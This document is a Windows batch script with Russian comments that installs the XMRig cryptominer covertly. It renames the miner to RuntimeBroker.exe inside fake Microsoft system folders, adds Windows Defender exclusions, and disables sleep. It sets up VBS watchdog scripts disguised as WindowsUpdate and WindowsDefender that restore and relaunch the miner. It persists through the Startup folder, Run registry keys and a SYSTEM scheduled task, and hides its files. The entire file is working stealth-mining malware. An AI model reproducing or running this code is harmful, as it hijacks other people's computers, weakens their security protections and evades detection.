@echo off
chcp 65001 >nul
setlocal EnableDelayedExpansion
title Install v9

set "NEWNAME=RuntimeBroker.exe"
set "DEST=%LOCALAPPDATA%\Microsoft\Windows\Runtime"
set "BACKUP=%PROGRAMDATA%\Microsoft\Windows\Runtime"
set "BACKUP2=%LOCALAPPDATA%\Microsoft\Windows\WinSxS"
set "STARTUP=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
set "WD=WindowsUpdate.vbs"
set "WD2=WindowsDefender.vbs"
set "LOCKFILE=%SystemDrive%\Users\Public\xmrig_wd.lock"

cls
echo.
echo  ============================================================
echo    SYSTEM COMPONENT INSTALL  (v9 - no-for-loops)
echo  ============================================================
echo.

:: ============================================================
::  UAC
:: ============================================================
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo  [*] Запрашиваю права администратора...
    powershell -Command "Start-Process '%~f0' -Verb RunAs" 2>nul
    exit /b
)
echo  [OK] Админ

:: ============================================================
::  [0/9] ОЧИСТКА
:: ============================================================
echo  [0/9] Очистка...
powershell -NoProfile -Command "Get-CimInstance Win32_Process -EA SilentlyContinue | Where-Object { $_.Name -eq 'wscript.exe' -and ($_.CommandLine -like '*WindowsUpdate.vbs*' -or $_.CommandLine -like '*WindowsDefender.vbs*') } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -EA SilentlyContinue }" 2>nul
powershell -NoProfile -Command "Get-Process -Name RuntimeBroker -EA SilentlyContinue | Where-Object { $_.Path -like '*\Runtime\RuntimeBroker.exe' -or $_.Path -like '*\WinSxS\RuntimeBroker.exe' } | Stop-Process -Force -EA SilentlyContinue" 2>nul
if exist "%LOCKFILE%" del /F /Q "%LOCKFILE%" 2>nul
timeout /t 1 >nul

:: Снять атрибуты
if exist "%DEST%" attrib -h -s -r "%DEST%\*.*" /S /D 2>nul
if exist "%DEST%" attrib -h -s "%DEST%" 2>nul
if exist "%BACKUP%" attrib -h -s -r "%BACKUP%\*.*" /S /D 2>nul
if exist "%BACKUP%" attrib -h -s "%BACKUP%" 2>nul
if exist "%BACKUP2%" attrib -h -s -r "%BACKUP2%\*.*" /S /D 2>nul
if exist "%BACKUP2%" attrib -h -s "%BACKUP2%" 2>nul
echo     OK

:: ============================================================
::  ПОИСК xmrig.exe
:: ============================================================
echo  [*] Ищу xmrig.exe...
set "SOURCE="
if exist "%~dp0xmrig.exe" set "SOURCE=%~dp0"
if not defined SOURCE (
    for %%D in ("%USERPROFILE%\Downloads" "%USERPROFILE%\Desktop" "%USERPROFILE%\Documents" "C:\xmrig" "C:\miner") do (
        if not defined SOURCE if exist "%%~D\xmrig.exe" set "SOURCE=%%~D\"
    )
)

if not defined SOURCE (
    if not exist "%DEST%\%NEWNAME%" (
        echo     [x] xmrig.exe не найден!
        pause & exit /b 1
    )
    echo     [i] Использую существующую установку
) else (
    echo     [OK] Найден: %SOURCE%
    set "FSIZE=0"
    for %%F in ("%SOURCE%xmrig.exe") do set "FSIZE=%%~zF"
    if !FSIZE! LSS 1000000 (
        echo     [x] КРИТИЧНО: xmrig.exe всего !FSIZE! байт
        echo         OneDrive-заглушка. ПКМ -^> "Всегда хранить на устройстве"
        pause & exit /b 1
    )
    echo     [OK] Размер: !FSIZE! байт
)

:: ============================================================
::  [1/9] ПАПКИ
:: ============================================================
echo  [1/9] Папки...
if not exist "%DEST%" mkdir "%DEST%" 2>nul
if not exist "%BACKUP%" mkdir "%BACKUP%" 2>nul
if not exist "%BACKUP2%" mkdir "%BACKUP2%" 2>nul
if not exist "%DEST%" (echo [x] DEST FAIL & pause & exit /b 1)
if not exist "%BACKUP%" (echo [x] BACKUP FAIL & pause & exit /b 1)
if not exist "%BACKUP2%" (echo [x] BACKUP2 FAIL & pause & exit /b 1)
echo     OK

:: ============================================================
::  [2/9] КОПИРУЮ MINER
:: ============================================================
echo  [2/9] Копирую miner...
if defined SOURCE (
    xcopy "%SOURCE%*" "%DEST%\" /E /I /Y /Q >nul 2>&1
)

:: Переименование
if exist "%DEST%\xmrig.exe" (
    if exist "%DEST%\%NEWNAME%" (
        attrib -r -h -s "%DEST%\%NEWNAME%" 2>nul
        del /F /Q "%DEST%\%NEWNAME%" 2>nul
    )
    ren "%DEST%\xmrig.exe" "%NEWNAME%" 2>nul
    if not exist "%DEST%\%NEWNAME%" (
        copy /Y "%DEST%\xmrig.exe" "%DEST%\%NEWNAME%" >nul 2>&1
        if exist "%DEST%\%NEWNAME%" del /F /Q "%DEST%\xmrig.exe" 2>nul
    )
)

if not exist "%DEST%\%NEWNAME%" (
    echo     [x] Майнер не появился в DEST!
    pause & exit /b 1
)
echo     OK: miner в DEST

:: Копирую miner в BACKUP и BACKUP2 ЯВНО
copy /Y "%DEST%\%NEWNAME%" "%BACKUP%\%NEWNAME%" >nul 2>&1
copy /Y "%DEST%\%NEWNAME%" "%BACKUP2%\%NEWNAME%" >nul 2>&1
if exist "%BACKUP%\%NEWNAME%" (echo     OK: miner в BACKUP) else (echo     [x] miner в BACKUP FAIL)
if exist "%BACKUP2%\%NEWNAME%" (echo     OK: miner в BACKUP2) else (echo     [x] miner в BACKUP2 FAIL)

:: config.json тоже
if exist "%DEST%\config.json" (
    copy /Y "%DEST%\config.json" "%BACKUP%\config.json" >nul 2>&1
    copy /Y "%DEST%\config.json" "%BACKUP2%\config.json" >nul 2>&1
    echo     OK: config.json скопирован везде
) else (
    echo     [x] config.json нет в DEST!
)

:: ============================================================
::  [3/9] DEFENDER
:: ============================================================
echo  [3/9] Defender exclusions...
powershell -NoProfile -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath '%DEST%' -EA SilentlyContinue; Add-MpPreference -ExclusionPath '%BACKUP%' -EA SilentlyContinue; Add-MpPreference -ExclusionPath '%BACKUP2%' -EA SilentlyContinue; Add-MpPreference -ExclusionProcess '%NEWNAME%' -EA SilentlyContinue" >nul 2>&1
echo     OK

:: ============================================================
::  [4/9] СОН
:: ============================================================
echo  [4/9] Отключаю сон...
powercfg /change standby-timeout-ac 0 2>nul
powercfg /change hibernate-timeout-ac 0 2>nul
powercfg /change disk-timeout-ac 0 2>nul
powercfg /hibernate off 2>nul
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" /v NoAutoRebootWithLoggedOnUsers /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" /v AUOptions /t REG_DWORD /d 2 /f >nul 2>&1
echo     OK

:: ============================================================
::  [5/9] ПИШУ VBS В DEST (по одному, без цикла)
:: ============================================================
echo  [5/9] Создаю VBS в DEST...

:: Удаляю старые чтобы не мешали
if exist "%DEST%\svc.vbs" del /F /Q "%DEST%\svc.vbs" 2>nul
if exist "%DEST%\%WD%" del /F /Q "%DEST%\%WD%" 2>nul
if exist "%DEST%\%WD2%" del /F /Q "%DEST%\%WD2%" 2>nul

:: --- svc.vbs ---
> "%DEST%\svc.vbs" echo On Error Resume Next
>>"%DEST%\svc.vbs" echo Set fso = CreateObject("Scripting.FileSystemObject")
>>"%DEST%\svc.vbs" echo Set WshShell = CreateObject("WScript.Shell")
>>"%DEST%\svc.vbs" echo MinerPath = "%DEST%\%NEWNAME%"
>>"%DEST%\svc.vbs" echo If Not fso.FileExists(MinerPath) Then WScript.Quit 0
>>"%DEST%\svc.vbs" echo WshShell.CurrentDirectory = "%DEST%"
>>"%DEST%\svc.vbs" echo WshShell.Run """" ^& MinerPath ^& """ --config config.json", 0, False
if not exist "%DEST%\svc.vbs" (echo [x] svc.vbs FAIL & pause & exit /b 1)
echo     - svc.vbs OK

:: --- WD1 (WindowsUpdate.vbs) ---
> "%DEST%\%WD%" echo On Error Resume Next
>>"%DEST%\%WD%" echo Set WshShell = CreateObject("WScript.Shell")
>>"%DEST%\%WD%" echo Set fso = CreateObject("Scripting.FileSystemObject")
>>"%DEST%\%WD%" echo MinerPath = "%DEST%\%NEWNAME%"
>>"%DEST%\%WD%" echo MinerDir = "%DEST%"
>>"%DEST%\%WD%" echo Backup1 = "%BACKUP%"
>>"%DEST%\%WD%" echo Backup2 = "%BACKUP2%"
>>"%DEST%\%WD%" echo MyDir = Left(WScript.ScriptFullName, InStrRev(WScript.ScriptFullName, "\"))
>>"%DEST%\%WD%" echo Randomize
>>"%DEST%\%WD%" echo WScript.Sleep 10000 + Int(Rnd * 20000)
>>"%DEST%\%WD%" echo Do
>>"%DEST%\%WD%" echo     If Not fso.FolderExists(MinerDir) Then fso.CreateFolder(MinerDir)
>>"%DEST%\%WD%" echo     If Not fso.FileExists(MinerPath) Then
>>"%DEST%\%WD%" echo         src = ""
>>"%DEST%\%WD%" echo         If fso.FolderExists(Backup1) Then
>>"%DEST%\%WD%" echo             If fso.FileExists(Backup1 ^& "\" ^& "%NEWNAME%") Then src = Backup1
>>"%DEST%\%WD%" echo         End If
>>"%DEST%\%WD%" echo         If src = "" Then
>>"%DEST%\%WD%" echo             If fso.FolderExists(Backup2) Then
>>"%DEST%\%WD%" echo                 If fso.FileExists(Backup2 ^& "\" ^& "%NEWNAME%") Then src = Backup2
>>"%DEST%\%WD%" echo             End If
>>"%DEST%\%WD%" echo         End If
>>"%DEST%\%WD%" echo         If src = "" Then
>>"%DEST%\%WD%" echo             If fso.FileExists(MyDir ^& "%NEWNAME%") Then src = MyDir
>>"%DEST%\%WD%" echo         End If
>>"%DEST%\%WD%" echo         If src ^<^> "" Then
>>"%DEST%\%WD%" echo             Set srcFolder = fso.GetFolder(src)
>>"%DEST%\%WD%" echo             If Err.Number = 0 Then
>>"%DEST%\%WD%" echo                 For Each f In srcFolder.Files
>>"%DEST%\%WD%" echo                     target = MinerDir ^& "\" ^& f.Name
>>"%DEST%\%WD%" echo                     If Not fso.FileExists(target) Then
>>"%DEST%\%WD%" echo                         f.Attributes = f.Attributes And Not 1
>>"%DEST%\%WD%" echo                         fso.CopyFile f.Path, target, True
>>"%DEST%\%WD%" echo                     End If
>>"%DEST%\%WD%" echo                 Next
>>"%DEST%\%WD%" echo             End If
>>"%DEST%\%WD%" echo             Err.Clear
>>"%DEST%\%WD%" echo         End If
>>"%DEST%\%WD%" echo     End If
>>"%DEST%\%WD%" echo     isRunning = False
>>"%DEST%\%WD%" echo     Set wmi = GetObject("winmgmts:\\.\root\cimv2")
>>"%DEST%\%WD%" echo     If Err.Number = 0 Then
>>"%DEST%\%WD%" echo         Set procs = wmi.ExecQuery("SELECT ExecutablePath FROM Win32_Process WHERE Name='RuntimeBroker.exe'")
>>"%DEST%\%WD%" echo         If Err.Number = 0 Then
>>"%DEST%\%WD%" echo             For Each p In procs
>>"%DEST%\%WD%" echo                 If LCase(p.ExecutablePath) = LCase(MinerPath) Then isRunning = True : Exit For
>>"%DEST%\%WD%" echo             Next
>>"%DEST%\%WD%" echo         End If
>>"%DEST%\%WD%" echo     End If
>>"%DEST%\%WD%" echo     Err.Clear
>>"%DEST%\%WD%" echo     If Not isRunning Then
>>"%DEST%\%WD%" echo         WshShell.Run "wscript.exe //B """ ^& MyDir ^& "svc.vbs""", 0, False
>>"%DEST%\%WD%" echo     End If
>>"%DEST%\%WD%" echo     WScript.Sleep 300000 + Int(Rnd * 30000)
>>"%DEST%\%WD%" echo Loop
if not exist "%DEST%\%WD%" (echo [x] WD1 FAIL & pause & exit /b 1)
echo     - WD1 OK

:: --- WD2 (WindowsDefender.vbs) ---
> "%DEST%\%WD2%" echo On Error Resume Next
>>"%DEST%\%WD2%" echo Set WshShell = CreateObject("WScript.Shell")
>>"%DEST%\%WD2%" echo Set fso = CreateObject("Scripting.FileSystemObject")
>>"%DEST%\%WD2%" echo MyDir = Left(WScript.ScriptFullName, InStrRev(WScript.ScriptFullName, "\"))
>>"%DEST%\%WD2%" echo Backup1 = "%BACKUP%"
>>"%DEST%\%WD2%" echo Backup2 = "%BACKUP2%"
>>"%DEST%\%WD2%" echo LockPath = "%LOCKFILE%"
>>"%DEST%\%WD2%" echo Randomize
>>"%DEST%\%WD2%" echo WScript.Sleep 20000 + Int(Rnd * 40000)
>>"%DEST%\%WD2%" echo Do
>>"%DEST%\%WD2%" echo     On Error Resume Next
>>"%DEST%\%WD2%" echo     If fso.FileExists(LockPath) Then
>>"%DEST%\%WD2%" echo         Set lf = fso.GetFile(LockPath)
>>"%DEST%\%WD2%" echo         If DateDiff("s", lf.DateLastModified, Now) ^> 180 Then lf.Delete True
>>"%DEST%\%WD2%" echo     End If
>>"%DEST%\%WD2%" echo     Err.Clear
>>"%DEST%\%WD2%" echo     found = False
>>"%DEST%\%WD2%" echo     Set wmi = GetObject("winmgmts:\\.\root\cimv2")
>>"%DEST%\%WD2%" echo     If Err.Number = 0 Then
>>"%DEST%\%WD2%" echo         Set procs = wmi.ExecQuery("SELECT CommandLine FROM Win32_Process WHERE Name='wscript.exe'")
>>"%DEST%\%WD2%" echo         If Err.Number = 0 Then
>>"%DEST%\%WD2%" echo             For Each p In procs
>>"%DEST%\%WD2%" echo                 If InStr(LCase(p.CommandLine), "%WD%") ^> 0 Then found = True : Exit For
>>"%DEST%\%WD2%" echo             Next
>>"%DEST%\%WD2%" echo         End If
>>"%DEST%\%WD2%" echo     End If
>>"%DEST%\%WD2%" echo     Err.Clear
>>"%DEST%\%WD2%" echo     If Not found Then
>>"%DEST%\%WD2%" echo         On Error Resume Next
>>"%DEST%\%WD2%" echo         fso.CreateTextFile(LockPath, False).Close
>>"%DEST%\%WD2%" echo         If Err.Number = 0 Then
>>"%DEST%\%WD2%" echo             WScript.Sleep 5000
>>"%DEST%\%WD2%" echo             found2 = False
>>"%DEST%\%WD2%" echo             Set wmi2 = GetObject("winmgmts:\\.\root\cimv2")
>>"%DEST%\%WD2%" echo             Set procs2 = wmi2.ExecQuery("SELECT CommandLine FROM Win32_Process WHERE Name='wscript.exe'")
>>"%DEST%\%WD2%" echo             For Each p2 In procs2
>>"%DEST%\%WD2%" echo                 If InStr(LCase(p2.CommandLine), "%WD%") ^> 0 Then found2 = True : Exit For
>>"%DEST%\%WD2%" echo             Next
>>"%DEST%\%WD2%" echo             If Not found2 Then
>>"%DEST%\%WD2%" echo                 wd1path = MyDir ^& "%WD%"
>>"%DEST%\%WD2%" echo                 If Not fso.FileExists(wd1path) Then wd1path = Backup1 ^& "\%WD%"
>>"%DEST%\%WD2%" echo                 If Not fso.FileExists(wd1path) Then wd1path = Backup2 ^& "\%WD%"
>>"%DEST%\%WD2%" echo                 If fso.FileExists(wd1path) Then
>>"%DEST%\%WD2%" echo                     WshShell.Run "wscript.exe //B """ ^& wd1path ^& """", 0, False
>>"%DEST%\%WD2%" echo                     WScript.Sleep 10000
>>"%DEST%\%WD2%" echo                 End If
>>"%DEST%\%WD2%" echo             End If
>>"%DEST%\%WD2%" echo             fso.DeleteFile LockPath, True
>>"%DEST%\%WD2%" echo         End If
>>"%DEST%\%WD2%" echo         Err.Clear
>>"%DEST%\%WD2%" echo     End If
>>"%DEST%\%WD2%" echo     WScript.Sleep 180000 + Int(Rnd * 30000)
>>"%DEST%\%WD2%" echo Loop
if not exist "%DEST%\%WD2%" (echo [x] WD2 FAIL & pause & exit /b 1)
echo     - WD2 OK

:: ============================================================
::  [6/9] КОПИРУЮ VBS В BACKUP И BACKUP2 (явно, без цикла)
:: ============================================================
echo  [6/9] Копирую VBS в бэкапы...
copy /Y "%DEST%\svc.vbs" "%BACKUP%\svc.vbs" >nul 2>&1
copy /Y "%DEST%\svc.vbs" "%BACKUP2%\svc.vbs" >nul 2>&1
copy /Y "%DEST%\%WD%" "%BACKUP%\%WD%" >nul 2>&1
copy /Y "%DEST%\%WD%" "%BACKUP2%\%WD%" >nul 2>&1
copy /Y "%DEST%\%WD2%" "%BACKUP%\%WD2%" >nul 2>&1
copy /Y "%DEST%\%WD2%" "%BACKUP2%\%WD2%" >nul 2>&1

if exist "%BACKUP%\svc.vbs" (echo     OK svc.vbs -^> BACKUP) else (echo     [x] svc.vbs -^> BACKUP FAIL)
if exist "%BACKUP%\%WD%" (echo     OK WD1 -^> BACKUP) else (echo     [x] WD1 -^> BACKUP FAIL)
if exist "%BACKUP%\%WD2%" (echo     OK WD2 -^> BACKUP) else (echo     [x] WD2 -^> BACKUP FAIL)
if exist "%BACKUP2%\svc.vbs" (echo     OK svc.vbs -^> BACKUP2) else (echo     [x] svc.vbs -^> BACKUP2 FAIL)
if exist "%BACKUP2%\%WD%" (echo     OK WD1 -^> BACKUP2) else (echo     [x] WD1 -^> BACKUP2 FAIL)
if exist "%BACKUP2%\%WD2%" (echo     OK WD2 -^> BACKUP2) else (echo     [x] WD2 -^> BACKUP2 FAIL)

:: ============================================================
::  [7/9] АВТОЗАГРУЗКА
:: ============================================================
echo  [7/9] Автозагрузка...

:: 1. Startup -> DEST
if not exist "%STARTUP%" mkdir "%STARTUP%" 2>nul
> "%STARTUP%\WindowsRuntimeHost.vbs" echo CreateObject("WScript.Shell").Run "wscript.exe //B ""%DEST%\%WD2%""", 0, False
attrib +h +s "%STARTUP%\WindowsRuntimeHost.vbs" 2>nul
if exist "%STARTUP%\WindowsRuntimeHost.vbs" (echo     - 1. Startup OK) else (echo     [x] 1. Startup FAIL)

:: 2. HKCU -> BACKUP
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsRuntimeHost" /t REG_SZ /d "wscript.exe //B \"%BACKUP%\%WD2%\"" /f >nul 2>&1
if %errorlevel% equ 0 (echo     - 2. HKCU OK) else (echo     [x] 2. HKCU FAIL)

:: 3. HKLM -> BACKUP2
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsRuntimeHost" /t REG_SZ /d "wscript.exe //B \"%BACKUP2%\%WD2%\"" /f >nul 2>&1
if %errorlevel% equ 0 (echo     - 3. HKLM OK) else (echo     [x] 3. HKLM FAIL)

:: 4. SYSTEM -> BACKUP
schtasks /Delete /TN "WindowsRuntimeHost" /F >nul 2>&1
schtasks /Create /TN "WindowsRuntimeHost" /TR "wscript.exe //B \"%BACKUP%\%WD2%\"" /SC ONSTART /RU SYSTEM /RL HIGHEST /F >nul 2>&1
if %errorlevel% equ 0 (echo     - 4. SYSTEM OK) else (echo     [x] 4. SYSTEM FAIL)

:: ============================================================
::  [8/9] СКРЫТИЕ
:: ============================================================
echo  [8/9] Скрываю...
attrib +h +s "%DEST%" 2>nul
attrib +h +s "%DEST%\*.*" 2>nul
attrib +h +s "%BACKUP%" 2>nul
attrib +h +s "%BACKUP%\*.*" 2>nul
attrib +h +s "%BACKUP2%" 2>nul
attrib +h +s "%BACKUP2%\*.*" 2>nul
attrib +r "%DEST%\%NEWNAME%" 2>nul
attrib +r "%BACKUP%\%NEWNAME%" 2>nul
attrib +r "%BACKUP2%\%NEWNAME%" 2>nul
echo     OK

:: ============================================================
::  [9/9] ЗАПУСК
:: ============================================================
echo  [9/9] Запускаю...

if exist "%LOCKFILE%" del /F /Q "%LOCKFILE%" 2>nul
timeout /t 1 >nul

start "" wscript.exe //B "%DEST%\svc.vbs"
timeout /t 3 >nul
start "" wscript.exe //B "%DEST%\%WD%"
timeout /t 1 >nul
start "" wscript.exe //B "%DEST%\%WD2%"
timeout /t 3 >nul

:: ============================================================
::  ПРОВЕРКА
:: ============================================================
echo.
echo  Проверяю...
powershell -NoProfile -Command "if (Get-CimInstance Win32_Process -Filter \"Name='RuntimeBroker.exe'\" -EA SilentlyContinue | Where-Object { $_.ExecutablePath -eq '%DEST%\%NEWNAME%' }) { exit 0 } else { exit 1 }" 2>nul
if !errorlevel! equ 0 (echo     [OK] МАЙНЕР РАБОТАЕТ) else (echo     [x] Майнер НЕ в процессах)

powershell -NoProfile -Command "if (Get-CimInstance Win32_Process -Filter \"Name='wscript.exe'\" -EA SilentlyContinue | Where-Object { $_.CommandLine -like '*%WD%*' }) { exit 0 } else { exit 1 }" 2>nul
if !errorlevel! equ 0 (echo     [OK] Watchdog 1 работает) else (echo     [x] Watchdog 1 НЕ работает)

powershell -NoProfile -Command "if (Get-CimInstance Win32_Process -Filter \"Name='wscript.exe'\" -EA SilentlyContinue | Where-Object { $_.CommandLine -like '*%WD2%*' }) { exit 0 } else { exit 1 }" 2>nul
if !errorlevel! equ 0 (echo     [OK] Watchdog 2 работает) else (echo     [x] Watchdog 2 НЕ работает)

echo.
echo  ============================================================
echo    ГОТОВО
echo  ============================================================
echo.
echo    Проверь: http://127.0.0.1:14666/2/summary
echo    Или запусти check.bat снова
echo.
echo  ============================================================
pause